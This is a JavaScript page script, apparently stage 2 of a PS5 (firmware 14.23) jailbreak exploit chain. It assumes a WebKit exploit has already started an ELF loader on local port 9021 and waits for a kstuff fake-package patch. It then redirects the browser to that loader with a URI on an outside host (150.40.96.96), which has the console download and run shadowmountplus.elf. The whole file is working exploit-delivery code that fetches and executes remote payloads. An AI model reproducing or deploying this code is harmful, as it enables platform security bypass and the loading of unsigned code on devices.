/*
 * Guide page, stage 2 (loaded when the session cookie s2 is present).
 *
 * The WebKit chain already ran in this boot and elfldr is listening on
 * 127.0.0.1:9021. The page counts down for the kstuff FPKG patch and then
 * navigates to the local loader URL for ShadowMountPlus.
 */
(function () {
  'use strict';

  var P = {
    shadowmount: 'http://150.40.96.96/payloads/shadowmountplus.elf',
    smpWaitMs: 55000, // wait this long after the chain completed (kstuff requested ~4 s after)
  };

  function cookie(name) {
    var m = document.cookie.match(new RegExp('(?:^|;\\s*)' + name + '=([^;]*)'));
    return m ? decodeURIComponent(m[1]) : '';
  }
  function setCookie(name, value) {
    document.cookie = name + '=' + encodeURIComponent(String(value)) + '; path=/';
  }
  function status(text) {
    try {
      var el = document.getElementById('status');
      if (el) el.textContent = text;
    } catch (e) {}
  }
  function loaderUrl(u) {
    return (
      'http://127.0.0.1:9021/?uri=' +
      encodeURIComponent(u + (u.indexOf('?') < 0 ? '?pipe=0' : '&pipe=0')) +
      '&x=1'
    );
  }

  var s2 = Number(cookie('s2') || 0);
  var s2s = Number(cookie('s2s') || 0);
  var now = Date.now();

  if (!s2 || now - s2 > 1800000) {
    document.cookie = 's2=; path=/; max-age=0';
    document.cookie = 's2s=; path=/; max-age=0';
    status('PS5 14.23\n\nNo active session. Opening User\'s Guide again will run the chain.');
    return;
  }

  if (s2s) {
    status(
      'PS5 14.23 — payloads loaded\n\n' +
        'kstuff and ShadowMountPlus were requested in this boot.\n' +
        'ShadowMountPlus web UI: http://<console-ip>:10101\n' +
        'ftpsrv (if loaded): port 2121\n\n' +
        'More payloads: http://150.40.96.96/control.html\n' +
        'Reboot the console to run the chain again.',
    );
    return;
  }

  var wait = s2 + P.smpWaitMs - now;
  if (wait < 3000) wait = 3000;
  var secs = Math.ceil(wait / 1000);

  function paint() {
    status(
      'PS5 14.23 — chain complete\n\n' +
        'ELF loader is running on TCP 9021.\n' +
        'Requesting ShadowMountPlus in ' + secs + ' s (waiting for the kstuff FPKG patch)...\n' +
        'Keep this page open.',
    );
  }
  paint();

  var timer = setInterval(function () {
    secs--;
    if (secs <= 0) {
      clearInterval(timer);
      setCookie('s2s', String(Date.now()));
      status('PS5 14.23 — requesting ShadowMountPlus...');
      location.href = loaderUrl(P.shadowmount);
    } else {
      paint();
    }
  }, 1000);
})();
